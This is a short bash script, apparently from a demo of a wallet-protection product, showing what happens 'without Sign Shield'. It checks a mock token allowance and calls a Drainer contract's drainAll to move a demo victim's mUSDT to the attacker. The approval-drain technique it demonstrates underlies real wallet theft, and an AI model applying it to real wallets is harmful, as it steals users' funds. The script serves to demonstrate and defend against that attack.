#!/usr/bin/env bash
# "Without Sign Shield": after the demo wallet approved the Drainer, take its mUSDT.
source "$(dirname "$0")/_common.sh"
VICTIM="${1:-$DEMO_WALLET_ADDRESS}"
TOKEN="$(json_addr mock_token)"; DRAINER="$(json_addr drainer)"
ALLOW="$(cast call "$TOKEN" "allowance(address,address)(uint256)" "$VICTIM" "$DRAINER" --rpc-url "$RPC" | first_word)"
echo "Victim balance before : $(mUSDT "$(balance_of "$VICTIM")") mUSDT"
if [[ "$ALLOW" == "0" ]]; then
  echo "The demo wallet has not approved the Drainer, so nothing can be taken. Sign Shield did its job."
  exit 0
fi
send_as_deployer "$DRAINER" "drainAll(address,address)" "$TOKEN" "$VICTIM"
echo "Victim balance after  : $(mUSDT "$(balance_of "$VICTIM")") mUSDT  (drained to the attacker)"
